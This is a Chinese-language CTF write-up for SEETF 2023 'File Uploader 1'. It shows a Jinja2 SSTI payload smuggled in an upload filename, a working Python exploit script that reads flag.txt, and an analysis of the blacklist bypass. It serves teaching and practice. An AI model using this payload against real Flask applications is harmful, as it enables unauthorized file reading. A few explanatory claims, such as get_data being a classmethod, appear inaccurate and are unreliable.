---
title: "[SEETF 2023] File Uploader 1：文件名进模板的 SSTI，附全程 500 的排查记录"
date: 2026-12-10 14:31:00 +0800
categories: [CTF竞赛]
tags: [SSTI, Jinja2, 文件上传, Flask, 文件名注入, waitress, SEETF]
---
{% raw %}


一道“洞不在上传、在文件名进了模板引擎”的 Flask 题：扩展名合法就保存，否则把 file.filename 拼进提示语再 render_template_string。照抄 WP 的 payload 却全程 500，对照实验定位到两个 WP 没写的坑——文件名必须带一个非白名单扩展名（.txt），否则 get_fileext 崩或被 .png 白名单直接保存，都到不了模板渲染；curl -F 会把逗号当分隔符截断 get_data(0,flag.txt)，必须手写 multipart body。最终用 {%print([].__class__.__base__.__subclasses__()[99].get_data(0,flag.txt))%}.txt 读 flag，附已验证跑通的 Python 脚本（回显即 flag）：NSSCTF{54b58880-8c95-4130-9690-42af88d5f8e3}。后段拆解这条链为何成立：黑名单堵了 {{ }}、|、globals 却漏了 print 和 __class__ 链，第 99 号类稳定是 FileLoader，get_data 第一个参数其实是 cls。
![image-20261102205359-i8ynjrg](https://toxic1-sudo.github.io/assets/posts/seetf2023-file-uploader-ssti/image-20261102205359-i8ynjrg.png)
## 一、我先按 WP 直接打，结果全程 500
WP 里的 payload 是：
```jinja
{% print([].__class__.__base__.__subclasses__()[99].get_data(0,'flag.txt')) %}
```
直接塞进 filename，服务端 `500 Internal Server Error`（`Server: waitress`）。对照实验才定位到原因：
| 文件名 | 结果 | 说明 |
| --- | --- | --- |
| `a.txt` | 200，回显 `a.txt is not valid...` | 走 else 分支，模板渲染正常 |
| `a`（无扩展名） | 500 | `get_fileext()` 对没有点的文件名抛异常 |
| `x{y` / `x%y` | 500 | Jinja2 语法错误 |
| `{%print(7*7)%}.txt` | 200，回显 `49.txt` | 注入成功 |
| `{%print(7*7)%}.png` | 302 | `.png` 是白名单，直接保存，模板根本不渲染 |
两个结论，WP 里没写但必须踩：
- 文件名必须带一个非白名单的扩展名（`.txt` 最省事）。没扩展名时 `get_fileext` 会崩，`.png` 又直接走成功分支，都到不了 `render_template_string`。
- 不能用  curl -F  传这个 payload。`curl` 把 `-F` 值里的逗号当字段分隔符，`get_data(0,'flag.txt')` 会被它截断成 `get_data(0`，然后 500/000。必须手写 multipart body，或者用 Python 发。
## 二、最终可复现步骤
```python
# exp.py  — 已验证跑通
import urllib.request, uuid, http.cookiejar

BASE = 'http://node4.anna.nssnode.cn:21024'
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
op.open(BASE + '/')                       # 拿 session（里面存 uuid）

payload = "{%print([].__class__.__base__.__subclasses__()[99].get_data(0,'flag.txt'))%}.txt"

b = '----WebKitFormBoundary' + uuid.uuid4().hex
body  = ('--%s\r\n' % b).encode()
body += b'Content-Disposition: form-data; name="file"; filename="' + payload.encode() + b'"\r\n'
body += b'Content-Type: image/png\r\n\r\n'
body += b'test\r\n'
body += ('--%s--\r\n' % b).encode()

req = urllib.request.Request(BASE + '/upload', data=body)
req.add_header('Content-Type', 'multipart/form-data; boundary=' + b)
print(op.open(req, timeout=20).read().decode('utf-8', 'ignore'))
```
回显：
```plaintext
b'NSSCTF{54b58880-8c95-4130-9690-42af88d5f8e3}\n'.txt is not valid because it is too big or has the wrong extension
```
（HTML 里尖括号会被转义成 `&#39;`，看内容就行。）
## 三、这条链为什么成立
1. 入口只有一条：`/upload` 里两个分支，扩展名合法就 `file.save()` 后 302 回 profile；否则把 `file.filename` 用 f-string 拼进提示语，再 `render_template_string()`。所以真正的洞不是文件上传，是文件名进了模板引擎。
2. 输出通道用  {%print()%}：l1 黑名单里有 `{{`、`}}`、`|`、`join`、`attr`、`globals`，`{{config}}` 这类常见姿势全堵死。但 `print` 语句不在名单里，Flask 的 Jinja2 环境原生支持 `{% print(x) %}`，直接当 echo 用。
3. 类链能走通：黑名单只封了 `globals`，没封 `__class__`、`__base__`、`__subclasses__`。而且这题的 l1 没有下划线  _——上一轮我按“过滤下划线”的思路绕了一大圈（用 `session.keys()` 取 `_`），是误判。
4. 第 99 号类：`[].__class__.__base__.__subclasses__()[99]` = `_frozen_importlib_external.FileLoader`。WP 里是写脚本从 0 到 99 爆破出来的，环境固定所以索引稳定（我这边实测也是 99，同一个镜像）。
5.  get_data(0,'flag.txt')  为什么能读：`FileLoader.get_data` 是个 classmethod，第一个参数是 `cls`（这里随便填 `0`），第二个才是路径。传相对路径 `flag.txt`，相对的是进程 CWD，也就是 app 所在目录——flag 就放在那。
6. 引号内容会二次校验：`re.findall(r"['\"](.*?)['\"]", template)` 把每对引号里的东西抓出来，要求匹配 `^[a-zA-Z0-9 \/\.\-]+$`，且不能命中 l2 那 400 多个命令名（`cat`、`file`、`bash`…）。`'flag.txt'` 纯字母加点，正好合规；写成 `'./flag.txt'` 也能过（斜杠在允许集里）。

{% endraw %}
